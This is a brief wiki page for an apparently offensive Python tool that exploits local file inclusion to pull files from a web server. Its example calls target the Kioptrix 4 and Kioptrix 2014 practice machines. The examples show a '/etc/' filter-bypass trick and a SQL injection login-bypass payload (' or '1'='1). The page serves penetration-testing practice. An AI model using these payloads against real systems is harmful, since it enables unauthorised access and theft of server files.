Welcome to the local-file-inclusion-recon wiki!

Python script specifically made to find interesting files by leveraging a local file inclusion vulnerability.

Example Usage: (Kioptrix 4) - Change '/etc/' to '/eetctc/' so filters can be bypassed. 

`recon = LFIRecon("http://IP/member.php?username=", "something went wrong with your", True, False, True)`

`recon.authenticate("http://IP/checklogin.php", {'myusername':'admin', 'mypassword':"' or '1'='1"})`

`recon.recover()`

Example Usage: (Kioptrix 2014) - No need to authenticate because vulnerability is publicly available

`recon = LFIRecon("http://IP/pChart2.1.3/examples/index.php?Action=View&Script=", "something went wrong with your", False, False, False)`

`recon.recover()`

Output:

![](https://pictr.com/images/2017/07/17/ZKeOf.png)

References:
* https://www.cyberciti.biz/faq/freebsd-apache-web-server-tutorial/
* https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/
